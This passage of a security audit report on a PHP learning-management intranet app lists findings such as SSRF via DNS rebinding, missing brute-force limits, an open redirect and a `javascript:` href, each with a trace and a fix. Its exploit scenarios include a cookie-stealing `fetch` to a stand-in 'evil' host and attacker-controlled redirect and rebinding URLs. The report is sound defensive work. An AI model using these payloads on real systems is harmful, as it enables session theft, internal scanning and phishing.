**Description.** `newsletter_edit.php` builds `$testUrl` from the POST-supplied `$apiUrl` (line 78) and fetches it with `@file_get_contents($testUrl, false, $context)` at line 146. The fetch is preceded by `validateOutboundApiBaseUrl($apiUrl)` (line 95), a reasonable SSRF guard: it requires `https`, rejects host `localhost`/`*.local`, and — only when the host is an IP literal — rejects `FILTER_FLAG_NO_PRIV_RANGE|NO_RES_RANGE` addresses. **The gap:** the private/reserved-range check only runs for IP literals (`filter_var FILTER_VALIDATE_IP`, line 60). A hostname is never resolved before the check, so an attacker-controlled DNS name that resolves to an internal address (e.g. `169.254.169.254`, `10.0.0.0/8`, `127.0.0.1`) passes the guard, and `file_get_contents` then connects to the internal target. `follow_location=>0` (line 143) prevents redirect-based bypass, but DNS-based bypass remains. Connect success/failure is reflected in the flash message, giving a blind internal port/host scanner; the Basic-auth header is sent to the chosen host.

**Attacker-controlled input trace.** `$_POST['api_url']` (line 78) → `validateOutboundApiBaseUrl()` (line 95, only rejects IP-literal private ranges) → `$testUrl = rtrim($apiUrl,'/').'/'.$formId.'/export?...'` (line 138) → `@file_get_contents($testUrl)` (line 146). Missing guard: no DNS resolution + post-resolution private-IP check.

**Impact.** An authenticated admin (`role_level >= 1`) can cause the server to issue HTTPS GETs to arbitrary internal hosts/ports (cloud metadata, internal services), with blind success/failure feedback and user-supplied Basic-auth credentials leaked to the chosen host. Bounded — admin-gated + CSRF-protected — so this is a defense-in-depth weakness rather than a privilege-boundary break under the A/B/C threat model. Verifier note: there is no rate limit on this test path, so an admin can re-submit to scan many internal targets.

**Exploit scenario.** An admin sets API URL to `https://rebind.attacker.example` (A record → `169.254.169.254` or an internal `10.x`), supplies any Form ID/credentials, and checks "Test connection". The guard passes (host is not an IP literal, not localhost, not `.local`), `file_get_contents` connects internally, the flash reveals whether the host/port responded, and the Basic-auth header is delivered to the attacker-controlled-resolution endpoint.

**Remediation.** After `parse_url`, resolve the host (`gethostbyname`/`dns_get_record` for A and AAAA) and run the `NO_PRIV_RANGE|NO_RES_RANGE` check against every resolved IP before fetching; reject if any resolved address is private/reserved/link-local. Pin the request to the validated IP (`curl` `CURLOPT_RESOLVE`) to avoid TOCTOU re-resolution. Keep `follow_location=0`. Consider an outbound allowlist of expected CHEFS hosts (`submit.digital.gov.bc.ca`).

**Verifier consensus:** real / real — DNS-bypass gap confirmed empirically; severity low (admin-gated + CSRF).

---

#### F-012 — Public open-access course gate has no rate limiting or lockout, enabling offline-speed brute force of a single reused code — LOW (confirmed)

- **CWE:** CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Location(s):** `includes/open_access_publish_service.php:209-213,42-46`; `open-access-code-manager.php:57-62,67-86`

**Description.** Open-access course pages are fully public (unauthenticated, Profile A) and gated solely by a single shared access code. Each generated static `.php` page compares the submitted code with `hash_equals($codeLiteral, $_GET['accesscode'])` and returns 403 on mismatch (`open_access_publish_service.php:209-213`). There is **no** rate limiting, failed-attempt counter, lockout, delay, or CAPTCHA anywhere in the generated page, the publisher, or any shipped web config. The code is a **single global value** stored once in `app_settings` (`open_access_code`) and embedded into every course's page — so one guessed/leaked code unlocks every open-access course at once. Rotated codes have ~49.5 bits of entropy (strong), but the absence of throttling means unlimited guesses at full HTTP speed against a high-value, single-shared secret.

**Attacker-controlled input trace.** SOURCE: attacker-supplied `$_GET['accesscode']` on a public generated page → SINK: `hash_equals(<embedded global code>, $code)` at `:210`. Guard present: constant-time compare (no timing oracle). Guard ABSENT: no per-IP/per-session throttling, backoff, lockout, or CAPTCHA.

**Impact.** An unauthenticated external attacker can brute-force the shared code at full request rate. Success exposes the content of all open-access courses simultaneously. Mitigating: default rotated code (~49.5 bits) makes brute force infeasible *as long as a strong rotated code is in use* — the risk is amplified if a short/weak code is set via `set_code` (F-013).

**Exploit scenario.** Attacker (Profile A) discovers an open-access URL pattern and scripts `GET /openaccess/<slug>.php?accesscode=<guess>` in a loop. With no rate limiting they iterate the keyspace (drastically faster if a weak `set_code` value was chosen) until a 200 is returned.

**Remediation.** Add brute-force protection in front of the access-code check: (1) front the generated `openaccess/` directory with a web-server rate limit (IIS Dynamic IP Restriction / Apache mod_evasive / nginx limit_req), OR (2) emit a shared guard include that records failed attempts per IP and enforces an increasing delay/lockout after N failures. Also enforce a higher minimum code length/entropy (F-013) and consider per-partner codes. Keep `hash_equals`.

**Verifier consensus:** real / real — rate-limit gap confirmed (zero grep hits for throttle/lockout); severity low given strong default rotated entropy.

---

#### F-013 — `set_code` permits a 5-character (~26-bit) open-access code on the sole public gate — LOW (confirmed)

- **CWE:** CWE-521 (Weak Password Requirements)
- **Location(s):** `open-access-code-manager.php:69,82`

**Description.** The super-only `set_code` action validates the chosen code with `preg_match('/^[a-z0-9]{5,20}$/', $newCode)` (line 69) and stores it verbatim as the live `open_access_code` (line 82). The 36-character alphabet at the 5-character minimum yields only 36^5 ≈ 60.5M combinations (~25.9 bits) — far weaker than the ~49.5-bit rotate-path codes. Because this is the single global gate for all public open-access content and there is no rate limiting on the public endpoint (F-012), a short code is realistically brute-forceable.

**Attacker-controlled input trace.** SOURCE: super-user `$_POST['code']` → `preg_match /^[a-z0-9]{5,20}$/` (line 69) → `setAppSetting('open_access_code', $newCode)` (line 82) → embedded into every public page. Guard WEAK: minimum length 5 allows ~26-bit codes; no entropy floor. (Input source is a trusted super-user — this is a weak-validation-floor finding, not attacker-controlled-input-reaches-sink.)

**Impact.** A super-user can set an easily brute-forceable public access code, undermining the only gate on unauthenticated content. Lower likelihood than F-012 (requires a privileged user to pick a weak value).

**Exploit scenario.** An admin sets a memorable short code (e.g. `learn`) to share verbally. An external attacker, facing no rate limit, brute-forces the 5-char keyspace and gains access to all open-access content.

**Remediation.** Raise the minimum length (e.g. 10) and/or require minimum entropy for `set_code`, or remove the manual-set path in favour of generated codes only. Pair with the F-012 rate-limiting fix.

**Verifier consensus:** real / real — entropy math confirmed (36^5 ≈ 25.9 bits vs 31^10 ≈ 49.5 bits); severity low (trusted-actor input).

---

#### F-014 — Seed open-access code is generated with non-cryptographic `str_shuffle()` (Mersenne-Twister) — LOW (confirmed)

- **CWE:** CWE-338 (Use of Cryptographically Weak PRNG)
- **Location(s):** `tools/migrate_open_access_code.php:36`

**Description.** When no legacy code JSON is present, the migration tool creates the initial open-access code with `substr(str_shuffle('abcdefghjkmnpqrstuvwxyz23456789'), 0, 10)` (line 36). `str_shuffle()` uses PHP's non-cryptographic Mersenne-Twister PRNG. This seeded code becomes the live, single global public gate until someone rotates it. The tool is CLI-only (`enforceCliOnly`) and this is a fallback branch (only runs when legacy JSON is absent).

**Attacker-controlled input trace.** SOURCE: n/a (server-side seed generation) → `str_shuffle()`/Mersenne-Twister → `setAppSetting('open_access_code', $code)` → live public gate. Guard ABSENT: no CSPRNG (`random_int`/`random_bytes`), unlike the rotation path (`open-access-code-manager.php:57-61`).

**Impact.** The initially seeded public access code has predictable-PRNG-derived entropy. Combined with the absence of rate limiting (F-012), the seed code is more susceptible to guessing than a CSPRNG-generated rotation code. (Practical exploit is brute force given no rate limit, not MT-state recovery — the MT outputs are never exposed.)

**Exploit scenario.** On a fresh deployment without legacy JSON, the migration seeds a `str_shuffle`-derived code that is never rotated; an attacker brute-forces it (no rate limit) and accesses all open-access content.

**Remediation.** Replace the `str_shuffle()` seed with the same `random_int`-over-alphabet generation used by the rotate action (`open-access-code-manager.php:57-61`), or extract that into a shared helper called from both.

**Verifier consensus:** real / real — weak PRNG on the seed path confirmed; severity low (CLI-only, fallback branch, rotation path is strong).

---

#### F-015 — LearningHUB `new-partner-form.php` allows unbounded request/email generation: session rate limit is trivially bypassable and a submitter-supplied email receives confirmation mail — LOW (confirmed)

- **CWE:** CWE-770 (Allocation of Resources Without Limits)
- **Location(s):** `learninghub/partners/new-partner-form.php:13-21,90-99`; `includes/email_service.php:328-330,18-38`

**Description.** `new-partner-form.php` is an intentionally public request form whose only abuse control is a per-session counter (`$_SESSION['partner_form_submissions']`, filtered to the last hour, reject at count >= 3, lines 14-21). Because the limit lives entirely in the session, a scripted client that fetches a fresh session per submission resets the counter every request. Each successful POST (a) inserts a `partners` row (`status='requested'`) and a `partner_contacts` row, polluting the admin Requests queue, and (b) fires `partner.requested`, which sends to recipient_type `superusers` (all superadmins) **and** `submitter` (the attacker-controlled `contact_email`, `email_service.php:328-330`).

**Attacker-controlled input trace.** `$_POST['contact_email']` (line 28) → `$contactEmail` → `triggerEmailEvent('partner.requested', ['submitter_email' => $contactEmail, 'partner_name' => $name, ...])` (lines 90-96) → `resolveRecipients()` case `submitter` returns `[$context['submitter_email']]` (`email_service.php:328-330`) → `queueEmail()` to attacker-supplied address. Rate-limit guard is session-scoped → bypassed by fetching a fresh session per request. `contact_email` is not validated as an email (only `trim()`/`empty()`). No CAPTCHA, no IP throttle.

> Verifier correction: a *cookieless* request 403s at CSRF (no `$_SESSION['csrf_token']`), so the bypass is "fetch the form GET to mint a fresh session + CSRF token, then POST" — not "drop the cookie entirely". The bypass is real; the mechanics differ slightly from the original description.

**Impact.** Abuse/nuisance DoS: unbounded creation of bogus `requested` partner rows that flood the admin Requests tab, unbounded notification email to all superusers, and a low-grade email-relay primitive (confirmation email to any attacker-chosen address with attacker-influenced `{{partner_name}}`). Could exhaust CHES rate limits.

**Exploit scenario.** A client scripts: GET the form (new session + CSRF token) → POST with that cookie → repeat. Each request passes CSRF and the empty per-request counter, creating hundreds of `requested` rows and triggering hundreds of emails.

**Remediation.** Enforce rate limiting on a durable, non-client-controlled key (authenticated IDIR and/or source IP). Cap and dedupe partner-request inserts. Do not send a confirmation email to an unverified submitter address (or send only after admin review). Validate `contact_email`/`contact_idir`.

**Verifier consensus:** real / real — session-scoped rate-limit bypass and unvalidated submitter email confirmed; severity low.

---

#### F-016 — Class-change status update accepts an arbitrary, unvalidated status string (no whitelist) — LOW (confirmed)

- **CWE:** CWE-20 (Improper Input Validation)
- **Location(s):** `course-changes/update-status.php:6,21-22,31-50`

**Description.** `update-status.php` (`requireAuth()` + CSRF) writes `$_POST['status']` verbatim into `classes_changes.status` via a bound statement (no SQLi). There is **no whitelist** of allowed status values — only an `in_array($status, ['Completed','Closed'])` branch (line 35) that attempts completion metadata; any other string is accepted and persisted. The authorization angle (any user can update any record) is **by design** per §3.0 (reversible + fully audited via `audit_classes_changes_upd`, actor + IP, `schema.sql:1903-1919`) — this finding stands on its own as the **input-validation** gap.

**Attacker-controlled input trace.** `$_POST['status']` (line 22) → no whitelist → `UPDATE classes_changes SET Status=? WHERE id=?` (lines 44-50), parameter-bound.

> The `Completed`/`Closed` completion branch (lines 35-39) is **dead/broken** — it references dropped columns `CompletedDate`/`CompletedBy` (schema is now `completed_date`/`completed_by_person_id`) and throws. So exploitation is limited to writing arbitrary *other* status strings; the dead branch is a correctness bug to repair (this also resolves the only residual of the former F-026).

**Impact.** State-machine corruption: a record can be pushed into an off-list status that downstream review/filtering does not anticipate (e.g. hiding a request from a queue). Reversible, fully audited, no external side effect.

**Exploit scenario.** Profile B: a low-priv user POSTs a garbage `status` to `update-status.php` with their own CSRF token, suppressing a legitimate pending class-change request from the operations review queue.

**Remediation.** Validate `$status` against an explicit whitelist of legitimate class-change statuses before writing. While editing, repair or remove the dead `Completed`/`Closed` branch — point it at `completed_date`/`completed_by_person_id` and record the real actor via `getAuthenticatedUser()` instead of the `'System'` literal.

**Verifier consensus:** real / real — missing-whitelist validation gap confirmed; the authz/IDOR aspect is by-design under the re-triaged threat model (§3.0).

---

#### F-017 — Any authenticated IDIR can enumerate employee PII via the partner lookup endpoint — LOW (confirmed)

- **CWE:** CWE-639
- **Location(s):** `learninghub/partners/lookup-person.php:18-23,60-68`

**Description.** This is the lower-severity treatment of the same endpoint as F-005. `lookup-person.php` is gated only by `hubGetAuthenticatedIdir()` (any authenticated `REMOTE_USER`, **not** partner-contact membership and **not** people-table membership). It takes attacker-supplied `?idir=` and, after missing `partner_contacts` and `people`, calls `queryDemographicAPI($idir)` (lines 60-62), returning name, email, and title for any employee IDIR. No rate limiting; no check that the caller has any legitimate relationship to the partner portal.

**Attacker-controlled input trace.** Attacker (any authenticated IDIR) → `GET lookup-person.php?idir=<arbitrary employee idir>` → `hubGetAuthenticatedIdir()` returns non-null (passes) → `partner_contacts` miss, `people` miss → `queryDemographicAPI(arbitrary idir)` → name/email/title returned. No authorization tying the caller to a partner; no rate limit.

**Impact.** Authenticated PII enumeration of arbitrary employees and unthrottled fan-out to the external demographic API. Aggravating: because the gate never checks people-table membership, **any valid-IDIR BC Gov employee — including one with no LSApp account** — can hit this, broader than the rest of the app.

**Exploit scenario.** Profile A/B: any employee with an IDIR scripts GET requests iterating candidate IDIRs and harvests name/email/title for the whole organization.

**Remediation.** Require the caller to be authorized for at least one partner (or be an admin) before allowing arbitrary-IDIR lookups; restrict the lookup to the caller's own IDIR (as `lookup-contact.php` does); add per-session rate limiting on demographic-API-backed lookups. (Same fix as F-005.)

**Verifier consensus:** real / real — confirmed; tracked as a distinct (duplicate-scope) low entry to F-005's medium.

---

#### F-018 — Open redirect in LearningHUB `lookup-person.php` via unvalidated `?redirect` param — LOW (confirmed)

- **CWE:** CWE-601 (URL Redirection to Untrusted Site)
- **Location(s):** `learninghub/partners/lookup-person.php:27,33,80`

**Description.** `$redirect = $_GET['redirect'] ?? (...)` (line 27) is taken directly from the query string and passed verbatim to `header('Location: ' . $redirect)` at line 33 (when `idir` is empty) and line 80 (no-JS success path). There is **no** allowlist / same-origin / `str_starts_with(base)` validation — unlike the sibling redirect handlers (`surveys/sync.php:164`, `content-inventory/controller.php:31`, `links/controller.php:27`, which all gate the return URL with `str_starts_with($returnUrl, $base)`). The endpoint is gated only by `hubGetAuthenticatedIdir()`, and the redirect fires on normal browser navigation (no HX-Request header needed).

**Attacker-controlled input trace.** SOURCE: `$_GET['redirect']` (line 27). SINK: `header('Location: ' . $redirect)` (lines 33 and 80). ABSENT GUARD: no `str_starts_with($redirect, LEARNINGHUB_BASE_PATH/APP_BASE_PATH)` or host allowlist. The line-33 branch fires whenever `idir` is omitted on a plain GET; the line-80 branch on the non-htmx success path.

**Impact.** Phishing aid: a link under the trusted intranet/learninghub origin transparently bounces the victim to an attacker-controlled site. Requires a valid IDIR session (authenticated, not external), so severity is low; the link looks like a first-party learninghub URL.

**Exploit scenario.** Profile B. The attacker sends `https://intranet/learninghub/partners/lookup-person.php?redirect=https://hub-login.evil.example/`. The colleague clicks (trusting the intranet hostname); the server responds `302 Location: https://hub-login.evil.example/`.

**Remediation.** Validate `$redirect` before use: require it to start with `LEARNINGHUB_BASE_PATH` (or `APP_BASE_PATH`) and reject protocol-relative `//host` and absolute URLs, reusing the guard already present in `links/controller.php`/`content-inventory/controller.php`.

**Verifier consensus:** real / real — confirmed; severity downgraded medium→low (authenticated intranet, phishing-aid only, no data disclosure).

---

#### F-019 — Raw `PDOException` message (SQL/schema detail) shown to authenticated users on course request failure — LOW (confirmed)

- **CWE:** CWE-209 (Information Exposure Through an Error Message)
- **Location(s):** `course_request.php:276,290,334`

**Description.** In the course-request submit handler, a caught `PDOException` is stored verbatim into the session: `$_SESSION['error'] = 'Error creating course request: ' . $e->getMessage();` (line 276), read into `$error` (line 290), and rendered in an alert (line 334) — `htmlspecialchars`-escaped (so not XSS), but the raw SQLite driver message is shown. `course_request.php` is gated only by `requireAuth(false)` (any authenticated user), so a low-privilege internal user can trigger a constraint/type failure and read internal SQL error text. This contrasts with the correct pattern in `learninghub/partners/new-partner-form.php:103-107` (log server-side, show generic message).

**Attacker-controlled input trace.** SOURCE: a malformed course-request submission that triggers a `PDOException`. SINK: `$_SESSION['error'] = '... ' . $e->getMessage()` (line 276) → rendered at line 334. Reachability is concrete: `foreign_keys` is ON (`db_connection.php:32`) and step-2 FK IDs come unvalidated from `$_POST` into FK columns, so a `role_level 0` user can deterministically force a FOREIGN KEY constraint failure.

**Impact.** Internal SQL/schema detail disclosure to any authenticated employee. Low impact in isolation (schema is documented, audience is internal staff) but inconsistent with the app's own logging-then-generic-message pattern.

**Exploit scenario.** Profile B: the user submits the wizard with a value that violates a DB constraint, then reads the rendered alert echoing the raw SQLite error (column/constraint names).

**Remediation.** Match the `new-partner-form.php` pattern: `app_log('error', 'Course request failed', ['error' => $e->getMessage()])` server-side, and set the user-facing flash to a fixed message. Do not place driver messages in user-visible output.

**Verifier consensus:** real / real — confirmed; severity low (internal-only, schema documented, escaped output).

---

#### F-020 — Session cookie `Secure` flag and HSTS depend only on `$_SERVER['HTTPS']`; not honored behind a TLS-terminating proxy — LOW (confirmed)

- **CWE:** CWE-614 (Sensitive Cookie Without Secure Attribute)
- **Location(s):** `includes/auth.php:55-62,80-82`

**Description.** The session cookie's `Secure` attribute is set from `$sessionSecure = !empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off'` (lines 55-56), and the Strict-Transport-Security header is emitted under the same condition (lines 80-81). Nothing in the codebase inspects `X-Forwarded-Proto`/`X-Forwarded-Ssl` (confirmed: zero matches). If a reverse proxy / load balancer terminates TLS and forwards plain HTTP to PHP, `$_SERVER['HTTPS']` is unset, the session cookie is issued **without** `Secure`, and HSTS is never sent. Combined with `session.use_strict_mode` not being enabled (PHP default 0), this widens the window for cookie interception/pre-seeding.

**Attacker-controlled input trace.** SOURCE: deployment topology where TLS is terminated upstream and the backend receives HTTP. SINK: `session_set_cookie_params(['secure' => $sessionSecure,...])` (lines 57-62) emits the cookie without `Secure`; the HSTS header (lines 80-81) is skipped. ABSENT GUARD: no fallback to `$_SERVER['HTTP_X_FORWARDED_PROTO'] === 'https'` (or a config flag).

**Impact.** Session cookie may traverse a plaintext hop without `Secure`, enabling interception; absence of HSTS removes downgrade protection. Severity is conditional on the production proxy topology, which is not in-repo. (See F-009 in Appendix A for the disputed higher-severity framing of the same defect — one verifier found documentation indicating a single-server IIS/FastCGI deployment where IIS sets the HTTPS server variable natively, which would mitigate this.)

**Exploit scenario.** Profile C / network-adjacent: production terminates TLS at a load balancer and speaks HTTP to PHP; the cookie is set without `Secure`; an attacker on the internal segment captures it in cleartext over the proxy-to-backend hop and replays it.

**Remediation.** Compute the HTTPS condition from a trusted forwarded header or an explicit config constant: `$isHttps = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https') || (defined('APP_FORCE_HTTPS') && APP_FORCE_HTTPS);` and use it for both the `Secure` flag and HSTS. Only trust `X-Forwarded-Proto` if the front proxy strips client-supplied copies. Also enable `session.use_strict_mode=1`.

**Verifier consensus:** real / real — code defect confirmed (zero forwarded-proto handling, no FORCE_HTTPS constant, no strict mode); severity low (config-conditional, not attacker-input-driven).

---

#### F-021 — Forged partner contact requests inject attacker-controlled content into internal team notification email — LOW (confirmed)

- **CWE:** CWE-345 (Insufficient Verification of Data Authenticity)
- **Location(s):** `learninghub/partners/contact-request.php:29-66`; `includes/email_service.php:104-113`

**Description.** The `contact-request.php` endpoint also fires the `partner-contact-request-team-notify` template (recipient_type `function`, function group 35 — the Partnership Management team). Its body embeds `requester_name`, `requester_email`, `requester_idir`, and `requester_title` directly from attacker POST fields (`email_service.php:109-110`). Because `partner_id`/`partner_name` are never validated against an actual partner record and the requester identity is never bound to the authenticated IDIR, any authenticated user can fabricate a "Partner Contact Request" for any partner name with arbitrary requester identity, delivered to the internal partnership-management list as a trustworthy internal notification.

**Attacker-controlled input trace.** SOURCE: `$_POST['partner_name','name','email','idir','title']` → `$request[...]` (lines 30-37; `sanitizeText` only normalizes, does not authenticate) → `triggerEmailEvent` context (lines 58-62) → `partner-contact-request-team-notify` template placeholders → function-group-35 recipients. No guard verifying the requester corresponds to the authenticated IDIR or that `partner_id` is real.

> Verifier note: `renderTemplate` (`email_service.php:287-292`) does **not** escape substituted values, so `requester_*` fields are HTML-injected unescaped into the internal notification email — stronger than plain text spoofing.

**Impact.** Internal staff receive a spoofed, attacker-authored "partner contact request" (e.g. impersonating a real partner contact / director) that they may action by granting partner-dashboard access, leading to unauthorized partner access being approved.

**Exploit scenario.** Profile B: a level-0 employee POSTs `requester_name='Jane Director'`, `requester_title='Executive Director'`, `partner_name='Major Partner Org'`. The partnership team receives an internal-looking email and approves the contact, granting management access to that partner's courses.

**Remediation.** Bind requester identity to the authenticated session (look up name/email/title/idir server-side from the IDIR) instead of trusting POST. Validate `partner_id` against the `partners` table and reject nonexistent partners. Escape template substitutions. Display that fields are self-reported.

**Verifier consensus:** real / real — confirmed social-engineering/spoofing primitive (with unescaped HTML in the internal email); severity low (authenticated, internal-team audience).

---

#### F-022 — Commenting on any change request fans out bounded internal notification email — LOW (by-design)

- **CWE:** CWE-770 (Allocation of Resources Without Limits) — *re-triaged from CWE-639*
- **Location(s):** `course-changes/add-comment.php:7,32-49,64-103`

**Assessment.** `add-comment.php` (`requireAuth()` + CSRF) lets any authenticated user comment on any `changeid` with no ownership check. Per §3.0 the comment mutation is **by design**: it is an append-only timeline row attributed to the **real authenticated user** via `getAuthenticatedUser()`/`getUserData()` (lines 32-34) — **not** spoofable (the first pass's "forge comments under their display name" framing was overstated) — and both insert and delete are audited (`audit_changes_timeline_ins/_del`, actor + IP). The body is `sanitizeText()`'d and is **not** a stored-XSS sink (`view.php` `htmlspecialchars` before Parsedown).

**Residual (Low — internal mail amplification).** The genuine residual is the email fan-out at `:96-103`: a comment triggers `course.change.comment` to a stakeholder list built from `created_by` + `assign_to` + active course-team members (`:64-90`), carrying a 200-char attacker-supplied preview. With no rate limit, a user can repeatedly notify a team. Recipients are **bounded and internal** (`recipient_type='dynamic'`, resolved from `people.email`; the commenter is filtered out) — no external/static recipient. Same class as F-008/F-015/F-021.

**Recommendation.** No authz change for the mutation (by-design, audited, reversible). Add a per-actor rate limit on `add-comment.php` to cap notification fan-out, and validate that `changeid` exists before notifying. Treat alongside the other mail-amplification findings.

**Verifier consensus:** re-triaged real→by-design (comment mutation) + Low (bounded internal mail amplification); comment confirmed attributed (not spoofable) and not an XSS sink.

---

#### F-023 — Any authenticated user can mass-flag the entire production `/Learning` inventory for deletion — LOW (confirmed)

- **CWE:** CWE-285 (Improper Authorization)
- **Location(s):** `content-inventory/controller.php:13,36-41,139-209`

**Description.** `controller.php` uses `requireAuth(false)` (any authenticated user) and only super-gates the approval actions (`approve`/`reject`/`approve_batch`/`reject_batch`, lines 36-41). The flagging actions `flag_files`, `flag_folder`, and `flag_all_matching` are **not** restricted (comment at line 35: "flagging is open to any authenticated user"). `flag_all_matching` (lines 139-209) lets any level-0 user flag up to 50,000 files per request matching broad filters, setting `files.queue_status='pending'` and creating `deletion_queue` rows. The 48GB / 260k-file production inventory can be flagged in 50k-file chunks across repeated requests.

**Attacker-controlled input trace.** SOURCE: `$_POST['action']='flag_all_matching'` with `$_POST['filter_folder']/'filter_extension'/'source'/'filter_type'` (lines 150-168) → parameterized WHERE (line 170) → `UPDATE files SET queue_status='pending'` for up to 50000 matches + `INSERT deletion_queue` rows (lines 192-205). Guard present only for approve/reject; flag_* actions have no role gate beyond `requireAuth(false)`.

**Impact.** A low-privilege user can pollute the deletion-review queue and flip `queue_status` on tens of thousands of production-inventory records, disrupting the soft-delete review workflow. Actual file deletion still requires a super to approve, which bounds the worst case. No audit logging on the flag path (stealthy).

**Exploit scenario.** Profile B: a level-0 user opens `content-inventory/files.php` (or `folder-detail.php`; note `queue.php` is super-only), obtains a CSRF token, and POSTs `action=flag_all_matching` with `filter_folder` set to a major root folder. Up to 50,000 files are flagged pending per request; repeating flags the whole inventory, burying legitimate review items.

**Remediation.** Require admin (`role_level >= 1`) or super for all flagging actions, not just approvals, or scope flagging to the user's own submissions. At minimum cap per-user flagging volume and require higher privilege for `flag_all_matching`/`flag_folder` bulk operations.

**Verifier consensus:** real / real — confirmed unauthorized mass state change; severity low (deletion still requires super approval).

---

#### F-024 — Unsynchronized read-modify-write of `partner_contact_requests.json` loses concurrent submissions — LOW (confirmed)

- **CWE:** CWE-367 (TOCTOU Race Condition)
- **Location(s):** `learninghub/partners/contact-request.php:44-50`

**Description.** `contact-request.php` stores requests by reading the entire `partner_contact_requests.json`, appending one element, and writing the whole file back (lines 44-50) with **no** file locking (no `flock`) and no atomic write. Two requests interleaving between `file_get_contents` (line 45) and `file_put_contents` (line 50) cause one submission to be silently dropped; a crash mid-write can corrupt the JSON.

**Attacker-controlled input trace.** SOURCE: concurrent POSTs to `contact-request.php` (any authenticated user) → two processes both `file_get_contents` (line 45), decode, append in-memory, `file_put_contents` (line 50). Last writer wins; the other append is lost. No `flock`/atomic-rename guard.

> Verifier note: the admin-side consumers of the same shared file (`partners/index.php:180-235`, `approve_contact_request`/`dismiss_contact_request`) also do unsynchronized read-modify-write **and** key off a client-supplied integer `req_index` via `array_splice` — worth fixing together.

**Impact.** Lost partner contact requests (integrity/availability of the admin Requests queue) and possible JSON corruption that breaks the requests list. Low security severity; a real correctness/availability defect on a multi-user path.

**Exploit scenario.** Two users submit within the same instant (or an attacker fires concurrent requests); one request silently vanishes — or a torn write corrupts the file and the admin Requests tab errors out.

**Remediation.** Move contact requests into SQLite (a row insert is atomic), as the schema does for other request types, or at minimum use `flock(LOCK_EX)` around the read-modify-write and write via temp file + rename.

**Verifier consensus:** real / real — confirmed unsynchronized RMW; severity low (authenticated, correctness/availability).

---

#### F-025 — Unvalidated URL scheme in pre-work link on public open-access course pages (`javascript:`/`data:` href) — LOW (likely)

- **CWE:** CWE-79
- **Location(s):** `includes/open_access_publish_service.php:189-193,76`

**Description.** The open-access course-page generator emits the course `pre_work` value into an anchor href. It is HTML-attribute-escaped via `htmlspecialchars(ENT_QUOTES)` at line 191 and used at lines 192-193: `'<a class="btn btn-lg btn-secondary" href="' . $preWorkUrl . '" target="_blank" rel="noopener">Pre-work Link</a>'`. `htmlspecialchars` prevents attribute breakout but the URL **scheme** is never validated. A stored `javascript:...` or `data:text/html,...` value survives `htmlspecialchars` intact and is emitted as a clickable href on the public page, whose generated CSP (line 220) includes `script-src 'unsafe-inline'`. On click, the `javascript:` URL executes.

**Attacker-controlled input trace.** SOURCE: `courses.pre_work` (read at line 76). Set via course editing (admin-controlled, `role_level >= 1`). SINK: href attribute on the public page (lines 192-193). GUARD PRESENT: `htmlspecialchars(ENT_QUOTES)` — stops attribute breakout but not scheme payloads. GUARD ABSENT: `validateUrl()`/scheme allowlist before emitting.

> This finding (F-025) and F-034 describe the same sink. One verifier rated F-025 uncertain/info because the input is admin-set (one verifier found no web form writes `pre_work` — only CSV import/migrations), making external exploitability very low. The sink and missing scheme-validation are real; classification depends on whether `pre_work` is ever attacker-influenceable.

**Impact.** Stored script execution on the public open-access page, but only when a course's `pre_work` has been set to a `javascript:`/`data:` URL by an admin (or via compromised import data) and a visitor clicks the button. Because the value is admin-set and requires a click, real-world likelihood is low.

**Exploit scenario.** Requires a malicious/compromised admin (Profile B) to seed `pre_work` to `javascript:fetch('https://evil/?c='+document.cookie)`. An unauthenticated visitor clicks "Pre-work Link" and the URL runs.

**Remediation.** Validate the scheme before emitting: run `pre_work` through `validateUrl()` or `preg_match('#^https?://#i', $preWork)` and emit the link only for http/https; otherwise render as plain text or drop. Validating `pre_work` on save (course_edit) is also advisable.

**Verifier consensus:** real / uncertain — sink and missing scheme guard confirmed; exploitability hinges on whether `pre_work` is attacker-writable (only CSV import/migration writes found), so classified "likely" / defense-in-depth.

---

### Disputed (reported here per task scope; see Appendix A for the disagreement detail)

#### F-009 — Session cookie `Secure` flag is dropped behind a TLS-terminating proxy (X-Forwarded-Proto not honored) — MEDIUM (disputed)

- **CWE:** CWE-614
- **Location(s):** `includes/auth.php:55-62,79-81`; `includes/open_access_publish_service.php:221`; `includes/footer.php:195`

**Description.** Same code defect as F-020, framed at medium severity: the `Secure` attribute and HSTS derive solely from `$_SERVER['HTTPS']`, with no `X-Forwarded-Proto`/`X-Forwarded-Ssl`/`REQUEST_SCHEME` fallback. In a TLS-terminating-proxy topology the session cookie (sole bearer of cached identity and `role_level`) is issued without `Secure` and HSTS is suppressed.

**Attacker-controlled input trace / Impact / Exploit.** As F-020. Whether exploitable hinges entirely on the unversioned web-server/proxy config.

**Remediation.** As F-020. Given this is a pure-HTTPS intranet app, hardcoding `secure=true` and emitting HSTS unconditionally (via a config constant) is the simplest robust fix.

**Verifier consensus:** real (medium) / mitigated (low) — the code claim is accurate; the second verifier found tracked deployment docs indicating a single-server IIS/FastCGI deployment (not a cleartext-forwarding proxy), where IIS sets the HTTPS server variable natively, which would neutralize the exploit. **Needs operational confirmation of the production topology.** See Appendix A.
---

## 4. Appendix A — Disputed / Uncertain findings needing manual review

These had a real-vs-mitigated split between the two independent verifiers, or hinge on facts not determinable from source. Each warrants an operational or maintainer decision.

| Ref | Title | Why disputed | Action needed |
|---|---|---|---|
| **F-009** | Session `Secure`/HSTS dropped behind TLS-terminating proxy (medium) | Verifier 1: real (code is accurate). Verifier 2: mitigated — tracked deployment docs describe a **single-server IIS/FastCGI** deployment where IIS sets the HTTPS server variable natively, so no cleartext proxy hop exists. | **Confirm the production topology.** If any TLS-terminating proxy/load-balancer forwards HTTP to PHP, fix per F-020/F-009. If it is genuinely single-server IIS with native HTTPS, the exploit does not arise — but hardcoding `secure=true` + unconditional HSTS is still the safest fix. |


> **F-026** was resolved by the §3.0 design-intent re-triage: the authorization aspect is **by-design** (reversible + fully audited class-change status update), so it no longer needs a manual authz decision. Its only residuals — a dead `Completed`/`Closed` branch referencing dropped columns, and the missing status whitelist — are tracked under **F-016**.

